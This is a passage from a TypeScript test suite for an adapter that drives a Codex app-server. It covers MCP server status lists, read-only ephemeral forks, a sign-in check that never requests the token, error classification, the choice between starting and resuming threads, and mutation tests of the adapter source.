      server.notifyAll('mcpServer/startupStatus/updated', { name: 'x'.repeat(70), status: 'ready', threadId: sid });
      await settle(60);
      assert.strictEqual(lists(server).length, n0, 'a name over 64 characters is not read');
      await ad.dispose();
    }
    // 5. announced, then gone (Paco's review): a name Codex no longer lists and Durbar did not send leaves no row; one Durbar sent keeps its row
    {
      const { server, ad, events } = make();
      server.mcpList = [item('d1'), item('ghost')];
      const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only', mcpServers: { d1: sent.d1, web: { type: 'stdio', command: 'node' } } });
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'ghost', status: 'ready', threadId: sid });
      server.notifyAll('mcpServer/startupStatus/updated', { name: 'web', status: 'failed', error: 'refused', threadId: sid });
      await until('ghost shown', () => (lastOf(events).some((r) => r.name === 'ghost')) || undefined);
      await settle(60);
      server.mcpList = [item('d1')]; // ghost is gone from the config
      challenge(server, sid, 'g1', 'd1');
      await until('ghost dropped', () => (!lastOf(events).some((r) => r.name === 'ghost')) || undefined);
      const names = lastOf(events).map((r) => r.name).sort();
      assert.deepStrictEqual(names, ['d1', 'web'], 'web (sent by Durbar, announced failed, not listed) keeps its row (kills replace-instead-of-merge)');
      assert.strictEqual(lastOf(events).find((r) => r.name === 'web')?.status, 'failed');
      await ad.dispose();
    }
    // 6. a switch made while a read is pending counts (the off list is read after the reads): u1 was read, then switched off, while codex_apps is pending
    {
      const { server, ad, events } = make();
      server.configMcpNames = ['u1'];
      server.mcpList = [item('d1'), item('u1')];
      const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only', mcpServers: { d1: sent.d1 } });
      await until('first list', () => (lastOf(events).length === 2) || undefined);
      await settle(60);
      server.mcpHoldName = 'codex_apps'; // the last name
      challenge(server, sid, 'c1', 'd1');
      await until('read pending', () => (server.heldMcpListCount() > 0) || undefined);
      await ad.setMcpEnabled!(sid, 'u1', false);
      server.releaseMcpList();
      await settle(100);
      assert.strictEqual(lastOf(events).find((r) => r.name === 'u1')?.status, 'disabled', 'switched off during the read: still off');
      await ad.dispose();
    }
    // 6b. names not known in time (config/read never answers): the read ends at the limit and the first message reads again
    {
      const { server, ad } = make();
      server.mcpList = [item('d1')];
      server.configReadNever = true;
      (ad as unknown as { mcpContextLimitMs: number }).mcpContextLimitMs = 40;
      const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only', mcpServers: { d1: sent.d1 } });
      await settle(150);
      assert.strictEqual(lists(server).length, 0, 'no name known in time: nothing asked');
      server.configReadNever = false;
      (ad as unknown as { mcpContextLimitMs: number }).mcpContextLimitMs = 10_000;
      await ad.send(sid, { text: 'hi' });
      await until('first message reads', () => (asked(server, 'd1') > 0) || undefined);
      await ad.dispose();
    }
    // 7. one failing server leaves the list as it was (the whole read is abandoned); a server that never answers is ended by the time limit
    {
      const { server, ad, events } = make();
      server.configMcpNames = ['u1'];
      server.mcpList = [item('d1'), item('u1')];
      const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only', mcpServers: { d1: sent.d1 } });
      await until('first list', () => (lastOf(events).length === 2) || undefined);
      await settle(60);
      const n = mcpEvents(events);
      server.mcpList = [item('d1', { runtimeStatus: 'failed' }), item('u1')]; // d1 is read first and changed; u1 fails after it
      server.mcpFailFor = 'u1';
      challenge(server, sid, 'f1', 'd1');
      await until('failed read asked', () => (asked(server, 'u1') >= 2) || undefined);
      await settle(60);
      assert.ok(!lastOf(events).some((r) => r.name === 'd1' && r.status === 'failed'), 'a failure in the second server leaves the first as it was (no partial update)');
      server.mcpFailFor = undefined;
      (ad as unknown as { mcpContextLimitMs: number }).mcpContextLimitMs = 40;
      server.mcpNeverFor = 'u1';
      challenge(server, sid, 'f2', 'd1');
      await settle(200);
      assert.ok(!lastOf(events).some((r) => r.name === 'd1' && r.status === 'failed'), 'a hung server: the limit ends the read, the list stays');
      server.mcpNeverFor = undefined;
      server.mcpList = [item('d1', { runtimeStatus: 'failed' }), item('u1')];
      challenge(server, sid, 'f3', 'd1');
      await until('a later read starts and lands (mcpRefreshing was freed)', () => (lastOf(events).some((r) => r.name === 'd1' && r.status === 'failed')) || undefined);
      assert.ok(mcpEvents(events) > n);
      await ad.dispose();
    }
    // 8. a quiet start reads nothing until the first message, then by name
    {
      const q = make();
      q.server.mcpList = [item('d1')];
      const qs = await q.ad.start({ workspace: dir(), permissionMode: 'read-only', quiet: true, mcpServers: sent });
      await q.server.flush();
      assert.strictEqual(lists(q.server).length, 0, 'a quiet start reads nothing');
      await q.ad.send(qs, { text: 'hi' });
      await until('first message list', () => (mcpEvents(q.events) > 0) || undefined);
      assert.ok(lists(q.server).length > 0 && bare(q.server) === 0, 'first message: every list names a server');
      await q.ad.dispose();
    }
  }

  // ---- spec 030 FR-034: the hand-off summary comes from an ephemeral, read-only fork; its events never reach the chat
  {
    const { server, ad, events } = make();
    const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only', quiet: true });
    await ad.send(sid, { text: 'hello' });
    await until('turn done', () => events.some((e) => e.type === 'status' && (e as { status: string }).status === 'idle'));
    await settle(50);
    const before = events.length;
    const r = await settles('summary', ad.handoffSummary!(sid));
    assert.strictEqual(r.summary, '## Goal\nFake fork summary.');
    const fork = server.wire.find((w) => w.method === 'thread/fork')!.params as Record<string, unknown>;
    assert.strictEqual(fork.ephemeral, true, 'the fork is not saved');
    assert.strictEqual(fork.approvalPolicy, 'never');
    assert.strictEqual(fork.sandbox, 'read-only', 'the fork cannot write');
    const turn = server.wire.filter((w) => w.method === 'turn/start').pop()!.params as { threadId: string; input: Array<{ text: string }> };
    assert.notStrictEqual(turn.threadId, fork.threadId, 'the prompt goes to the fork, not the session thread');
    assert.match(turn.input[0].text, /hand-off summary/);
    await until('fork unsubscribed', () => server.wire.some((w) => w.method === 'thread/unsubscribe' && (w.params as { threadId: string }).threadId === turn.threadId));
    const leaked = events.slice(before).filter((e) => e.type === 'output' || e.type === 'toolCall' || e.type === 'status');
    assert.deepStrictEqual(leaked.map(strip), [], 'nothing from the fork reaches the chat');
    await ad.stop(sid);
  }

  // ---- spec 040 FR-015: generateText on an ephemeral read-only thread in a child of its own; nothing reaches any session
  {
    const { server, ad, events } = make({ server: { turnScript: [
      { method: 'turn/started', params: { threadId: 'thr_main', turn: { id: 'turn_x', status: 'inProgress' } } },
      { method: 'item/completed', params: { threadId: 'thr_main', item: { type: 'agentMessage', id: 'm1', text: '{"name":"Sea"}' } } },
    ] } });
    const r = await settles('one-shot', ad.generateText!('make a theme'));
    assert.deepStrictEqual(r, { text: '{"name":"Sea"}' });
    const start = server.wire.find((w) => w.method === 'thread/start')!.params as Record<string, unknown>;
    assert.strictEqual(start.ephemeral, true);
    assert.strictEqual(start.sandbox, 'read-only');
    assert.strictEqual(start.approvalPolicy, 'never');
    assert.ok(typeof start.cwd === 'string' && !fs.existsSync(start.cwd as string), 'the temp folder is removed after');
    assert.strictEqual(events.length, 0, 'no session events');
  }

  // ---- spec 012 FR-156: verifySignIn asks OpenAI through account/rateLimits/read on a short-lived child; never the token
  {
    const cases: Array<[FakeCodexOptions, string]> = [
      [{}, 'signed-in'],
      [{ rateLimits: 'unauthorized' }, 'signed-out'],
      [{ rateLimits: 'unauthorized', authMethod: 'apikey' }, 'signed-in'], // real 2026-10-20: rate limits refuse an API-key sign-in that works
      [{ rateLimits: 'network' }, 'unknown'],
      [{ rateLimits: 'missing' }, 'unknown'], // falls back to getAuthStatus: signed in on this computer, not confirmed
      [{ rateLimits: 'missing', authMethod: null }, 'signed-out'],
    ];
    for (const [opts, want] of cases) {
      const { server, ad, events } = make({ server: opts });
      const r = await ad.verifySignIn!();
      assert.strictEqual(r.status, want, `verifySignIn with ${JSON.stringify(opts)}`);
      assert.ok(!r.detail || !/token|@/i.test(r.detail), 'the detail names no token or account');
      const methods = server.wire.map((w) => w.method);
      assert.deepStrictEqual(methods.slice(0, 3), ['initialize', 'initialized', 'account/rateLimits/read']);
      assert.ok(!methods.some((m) => m.startsWith('thread/') || m.startsWith('turn/')), 'no thread, no turn, no prompt');
      const auth = server.requests('getAuthStatus');
      assert.strictEqual(auth.length, opts.rateLimits === 'missing' || opts.rateLimits === 'unauthorized' ? 1 : 0, 'getAuthStatus only as the fallback');
      for (const a of auth) assert.deepStrictEqual(a.params, { includeToken: false, refreshToken: false }, 'the token is never asked for');
      await server.flush();
      assert.deepStrictEqual(server.live, [], 'the probe child is closed');
      assert.strictEqual(events.length, 0);
      await ad.dispose();
    }
    // Codex not found: unknown, nothing spawned
    const server = new FakeCodexServer();
    const ad = new CodexAdapter({ spawn: server.spawn, locate: async () => undefined, platform: 'linux', env: {} });
    assert.strictEqual((await ad.verifySignIn!()).status, 'unknown');
    assert.strictEqual(server.spawns.length, 0);
  }

  // ---- spec 012 FR-157: a turn that fails because of the sign-in is marked errorKind 'auth'; a usage limit is a coffee break, not
  {
    for (const [err, kind] of [[{ message: 'unexpected status 401 Unauthorized: token expired', codexErrorInfo: 'unauthorized' }, 'auth'], [{ message: 'You hit your usage limit', codexErrorInfo: 'usageLimitExceeded' }, undefined]] as const) {
      const { ad, events } = make({ server: { turnScript: [{ method: 'turn/completed', params: { threadId: 'thr_main', turn: { id: 'turn_1', status: 'failed', error: err } } }] } });
      const sid = await ad.start({ workspace: dir(), permissionMode: 'read-only', quiet: true });
      await ad.send(sid, { text: 'hi' });
      if (kind === undefined) { // a usage limit is a coffee break (spec 068, #646: the protocol's spelling), never an error and never a sign-in problem
        await until('usage limit', () => events.find((x) => x.type === 'usageLimit'));
        assert.ok(!events.some((x) => x.type === 'status' && x.status === 'error'), 'a usage limit is not an error');
        await ad.dispose();
        continue;
      }
      const e = await until('error status', () => events.find((x) => x.type === 'status' && x.status === 'error'));
      assert.strictEqual((e as { errorKind?: string }).errorKind, kind, `errorKind for ${err.message}`);
      assert.deepStrictEqual(eventProblems(e), []);
      await ad.dispose();
    }
  }

  // ---- spec 012 FR-523 (issue #2430): Codex writes a thread at its first turn, so a chat without one gets a new thread, not a resume
  {
    type Ad = typeof CodexAdapter;
    type Ctx = ReturnType<typeof open>;
    const echo = { echo: { type: 'stdio' as const, command: 'node' } };
    const open = (C: Ad) => {
      const server = new FakeCodexServer({});
      const ad = new C({ spawn: server.spawn, locate: async () => ({ path: BIN, version: '0.163.0' }), platform: 'linux', env: {}, appVersion: '9.9.9', closeGraceMs: 20, killGraceMs: 20 });
      const events: AgentEvent[] = [];
      ad.onEvent((e) => events.push(e));
      const count = (m: string): number => server.requests(m).length;
      const last = (m: string): Record<string, unknown> => server.requests(m).pop()!.params as Record<string, unknown>;
      return { server, ad, events, count, last };
    };
    const startOpts = () => ({ workspace: dir(), permissionMode: 'read-only' as const, mcpServers: echo, model: 'gpt-6-luna', reasoningEffort: 'low' as const });
    const newThread = (c: Ctx, sid: string, what: string): void => {
      assert.strictEqual(c.count('thread/resume'), 0, `${what}: no resume of an unsaved thread`);
      assert.strictEqual(c.count('thread/start'), 2, `${what}: a new thread`);
      assert.strictEqual(c.last('turn/start').threadId, 'thr_2', `${what}: the message goes to the new thread`);
      assert.strictEqual(c.ad.resumeIdOf(sid), 'thr_2', `${what}: the new thread is the one to remember`);
    };
    // a mode switch before the first message: mode, model and effort are kept, one "Ready"
    const modeSwitch = async (C: Ad, readError?: string): Promise<void> => {
      const c = open(C);
      const sid = await c.ad.start(startOpts());
      c.server.readError = readError;
      c.ad.setPermMode(sid, 'ask');
      await c.ad.send(sid, { text: 'hi' }).catch((e: Error) => assert.fail(`mode switch: the first message must go (${readError ?? 'the default answer'}): ${e.message}`));
      await c.server.flush();
      newThread(c, sid, 'mode switch');
      const fresh = c.last('thread/start');
      assert.strictEqual(fresh.approvalPolicy, 'on-request', 'mode switch: Ask first on the new thread');
      assert.strictEqual(fresh.sandbox, undefined, 'the limited profile, not full access');
      assert.strictEqual(c.last('turn/start').model, 'gpt-6-luna', 'mode switch: the model is kept');
      assert.strictEqual(c.last('turn/start').effort, 'low', 'mode switch: the effort is kept');
      assert.strictEqual(c.events.filter((e) => e.type === 'status' && /^Ready/.test(e.intent ?? '')).length, 1, 'mode switch: no second Ready');
      assert.ok(c.events.every((e) => e.sessionId === sid), 'mode switch: the same Durbar session');
      await c.ad.dispose();
    };
    const noRollout = (C: Ad): Promise<void> => modeSwitch(C, 'no rollout found for thread id thr_1'); // Codex's other words for it
    const mcpSwitch = async (C: Ad): Promise<void> => {
      const c = open(C);
      const sid = await c.ad.start(startOpts());
      await c.ad.setMcpEnabled(sid, 'echo', false);
      await c.ad.send(sid, { text: 'hi' });
      await c.server.flush();
      newThread(c, sid, 'MCP switch');
      assert.strictEqual((c.last('thread/start') as { config: { mcp_servers: Record<string, { enabled?: boolean }> } }).config.mcp_servers.echo.enabled, false, 'MCP switch: the switch is kept');
      await c.ad.dispose();
    };
    const ended = async (C: Ad): Promise<void> => {
      const c = open(C);
      const o = startOpts();
      const sid = await c.ad.start(o);
      await c.ad.stop(sid);
      await c.ad.start({ ...o, sessionId: sid, quiet: true });
      await c.ad.send(sid, { text: 'hi' });
      await c.server.flush();
      newThread(c, sid, 'End session');
      await c.ad.dispose();
    };
    // a saved thread resumes, and one Codex cannot read is reported, never replaced
    const sent = async (c: Ctx): Promise<string> => {
      const sid = await c.ad.start(startOpts());
      await c.ad.send(sid, { text: 'one' });
      await c.server.flush();
      c.server.endTurn(sid);
      await c.server.flush();
      return sid;
    };
    const saved = async (C: Ad): Promise<void> => {
      const c = open(C);
      const sid = await sent(c);
      c.ad.setPermMode(sid, 'ask');
      await c.ad.send(sid, { text: 'two' });
      await c.server.flush();
      assert.strictEqual(c.count('thread/start'), 1, 'saved: no new thread');
      assert.strictEqual(c.last('thread/resume').threadId, sid, 'saved: resumed');
      await c.ad.dispose();
    };
    const lost = async (c: Ctx, sid: string, what: string): Promise<void> => {
      c.server.threads.delete(sid);
      c.ad.setPermMode(sid, 'ask');
      await assert.rejects(c.ad.send(sid, { text: 'two' }), /could not be found/, what);
      assert.strictEqual(c.count('thread/start'), 1, what);
      await c.ad.dispose();
    };
    const afterReply = async (C: Ad): Promise<void> => {
      const c = open(C);
      // no notification of the turn here: only the accepted `turn/start` says it
      (c.ad as unknown as { onNotification(l: unknown, m: string, p: unknown): void }).onNotification = () => undefined;
      const sid = await c.ad.start(startOpts());
      await c.ad.send(sid, { text: 'one' });
      (c.ad as unknown as { sessions: Map<string, { turnId?: string }> }).sessions.get(sid)!.turnId = undefined;
      await lost(c, sid, 'after an accepted turn a lost thread is not replaced');
    };
    // a turn Codex starts by itself (an Autopilot goal) has no `turn/start`
    const ownTurn = async (C: Ad): Promise<void> => {
      const c = open(C);
      const sid = await c.ad.start(startOpts());
      c.server.goalTurn(sid);
      await c.server.flush();
      c.server.endTurn(sid);
      await c.server.flush();
      await lost(c, sid, 'after a turn Codex started a lost thread is not replaced');
    };
    const refused = async (C: Ad): Promise<void> => {
      const c = open(C);
      const sid = await c.ad.start(startOpts());
      const cwd = c.server.threads.get(sid)!;
      c.server.threads.delete(sid);
      await assert.rejects(c.ad.send(sid, { text: 'one' }), /thread not found/);
      c.server.threads.set(sid, cwd);
      c.ad.setPermMode(sid, 'ask');
      await c.ad.send(sid, { text: 'two' });
      await c.server.flush();
      newThread(c, sid, 'after a refused turn');
      await c.ad.dispose();
    };
    const previous = async (C: Ad): Promise<void> => {
      const c = open(C);
      await assert.rejects(c.ad.start({ ...startOpts(), resumeSessionId: 'thr_gone' }), /could not be found/, 'a previous session that cannot be read is not replaced');
      assert.strictEqual(c.count('thread/start'), 0, 'a previous session: no new thread');
      await c.ad.dispose();
    };
    const noAnswer = async (C: Ad): Promise<void> => {
      const c = open(C);
      const sid = await c.ad.start(startOpts());
      c.server.exitOn = 'thread/read';
      c.ad.setPermMode(sid, 'ask');
      await assert.rejects(c.ad.send(sid, { text: 'one' }), /could not be found/, 'no answer to the read: nothing is replaced');
      assert.strictEqual(c.count('thread/start'), 1, 'no answer to the read: no new thread');
      await c.ad.dispose();
    };
    // the read found it: from then on it is a saved thread
    const found = async (C: Ad): Promise<void> => {
      const c = open(C);
      const o = startOpts();
      const sid = await c.ad.start(o);
      c.server.save(sid);
      await c.ad.stop(sid);
      await c.ad.start({ ...o, sessionId: sid, quiet: true }); // the read finds it
      await lost(c, sid, 'after the read found it a lost thread is not replaced');
    };
    // `turn/start` or `thread/goal/set` with no answer: it may hold the message, so it is never replaced
    const unknown = (method: 'turn/start' | 'thread/goal/set') => async (C: Ad): Promise<void> => {
      const c = open(C);
      const o = { ...startOpts(), permissionMode: 'allow' as const };
      const sid = await c.ad.start(o);
      if (method === 'thread/goal/set') await c.ad.setAutopilot(sid, { limit: 5 });
      c.server.exitOn = method;
      await assert.rejects(c.ad.send(sid, { text: 'one' }));
      await c.server.flush();
      await settle(40);
      c.server.exitOn = undefined;
      await c.ad.stop(sid);
      await assert.rejects(c.ad.start({ ...o, sessionId: sid, quiet: true }), /could not be found/, `${method} without an answer: not replaced`);
      assert.strictEqual(c.count('thread/start'), 1, `${method} without an answer: no new thread`);
      await c.ad.dispose();
    };
    const goalAccepted = async (C: Ad): Promise<void> => {
      const c = open(C);
      // no notification here: only the accepted `thread/goal/set` says it
      (c.ad as unknown as { onNotification(l: unknown, m: string, p: unknown): void }).onNotification = () => undefined;
      const o = { ...startOpts(), permissionMode: 'allow' as const };
      const sid = await c.ad.start(o);
      (c.server as unknown as { opts: { goals?: boolean } }).opts.goals = true;
      await c.ad.setAutopilot(sid, { limit: 5 });
      await c.ad.send(sid, { text: 'one' });
      assert.strictEqual(c.count('thread/goal/set'), 1);
      c.server.threads.delete(sid);
      await c.ad.stop(sid);
      await assert.rejects(c.ad.start({ ...o, sessionId: sid, quiet: true }), /could not be found/, 'after an accepted goal a lost thread is not replaced');
      assert.strictEqual(c.count('thread/start'), 1, 'after an accepted goal: no new thread');
      await c.ad.dispose();
    };
    const otherError = async (C: Ad): Promise<void> => {
      const c = open(C);
      const sid = await c.ad.start(startOpts());
      c.server.readError = 'failed to read thread: disk';
      c.ad.setPermMode(sid, 'ask');
      await assert.rejects(c.ad.send(sid, { text: 'one' }), /could not be found/, 'another error of the read replaces nothing');
      assert.strictEqual(c.count('thread/start'), 1, 'another error of the read: no new thread');
      await c.ad.dispose();
    };
    // resumed from previous sessions, then a mode switch whose read fails
    const resumedThenLost = async (C: Ad): Promise<void> => {
      const c = open(C);
      c.server.threads.set('thr_old', dir());
      const cwd = c.server.threads.get('thr_old')!;
      const sid = await c.ad.start({ ...startOpts(), workspace: cwd, resumeSessionId: 'thr_old', quiet: true });
      c.server.threads.delete('thr_old');
      c.ad.setPermMode(sid, 'ask');
      await assert.rejects(c.ad.send(sid, { text: 'one' }), /could not be found/, 'a resumed session is never replaced');
      assert.strictEqual(c.count('thread/start'), 0, 'a resumed session: no new thread');
      await c.ad.dispose();
    };
    for (const check of [(C: Ad) => modeSwitch(C), noRollout, mcpSwitch, ended, saved, afterReply, ownTurn, refused, previous, noAnswer, found, unknown('turn/start'), unknown('thread/goal/set'), goalAccepted, otherError, resumedThenLost]) await check(CodexAdapter);
    const file = require.resolve('../src/adapters/codex');
    const src = fs.readFileSync(file, 'utf8');
    const mutants: [string, string, string, (C: Ad) => Promise<void>, RegExp][] = [
      ['an unsaved thread is resumed', 'this.unsaved.add(live.threadId)', 'void 0', modeSwitch, /the first message must go/],
      ['"thread not loaded" is not known', 'thread not loaded|no rollout found/i', 'no rollout found/i', modeSwitch, /the first message must go \(the default answer\)/],
      ['"no rollout found" is not known', 'thread not loaded|no rollout found/i', 'thread not loaded/i', noRollout, /the first message must go \(no rollout found/],
      ['an accepted turn does not count', 'this.unsaved.delete(params.threadId); // FR-523: accepted', ';', afterReply, /after an accepted turn/],
      ['a turn Codex started does not count', 'this.unsaved.delete(live.threadId); // FR-523: started', ';', ownTurn, /after a turn Codex started/],
      ['any thread is replaced', '!this.unsaved.has(resumeId) || ', '', previous, /a previous session that cannot be read is not replaced/],
      ['any error of the read replaces', ' || !isNotFound(e)', '', otherError, /another error of the read/],
      ['a failed read without an answer replaces', ' || !isNotFound(e)', '', noAnswer, /no answer to the read/],
      ['a found thread stays empty', 'this.unsaved.delete(resumeId); // FR-523: found', ';', found, /after the read found it/],
      ['an accepted goal does not count', 'this.unsaved.delete(live.threadId); // FR-523: the goal', ';  //', goalAccepted, /after an accepted goal/],
      ['a turn with no answer stays empty', 'this.unsaved.delete(params.threadId); // FR-523: no answer', '; //', unknown('turn/start'), /turn\/start without an answer/],
      ['a goal with no answer stays empty', 'this.unsaved.delete(live.threadId); // FR-523: no answer', '; //', unknown('thread/goal/set'), /goal\/set without an answer/],
      ['a resumed thread counts as empty', 'if (resumeId === undefined)\n                this.unsaved.add', 'this.unsaved.add', resumedThenLost, /a resumed session/],
    ];
    for (const [k, [name, from, to, check, re]] of mutants.entries()) {
      assert.strictEqual(src.split(from).length, 2, `the anchor of the mutant is there once: ${name}`);
      const copy = file.replace(/\.js$/, `.mutant-t728-${process.pid}-${k}.js`);
      try {
        fs.writeFileSync(copy, src.replace(from, () => to));
        // eslint-disable-next-line @typescript-eslint/no-require-imports
        await assert.rejects(check((require(copy) as { CodexAdapter: Ad }).CodexAdapter), re, `mutant: ${name}`);
      } finally { fs.rmSync(copy, { force: true }); }
    }
  }

  for (const d of tmp) fs.rmSync(d, { recursive: true, force: true });
  finished = true;
  // the fake child's pid can never be a real process: the default kill step would run taskkill on it on win32 (review of #769)
  for (const i of [0, 1, 7, 500]) {
    const pid = fakePid(i);
    assert.ok(pid % 2 === 1 && pid > 2_000_000_000, 'odd and above 2e9: not a Windows or Linux pid');
  }
  console.log('codex adapter: ok');
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
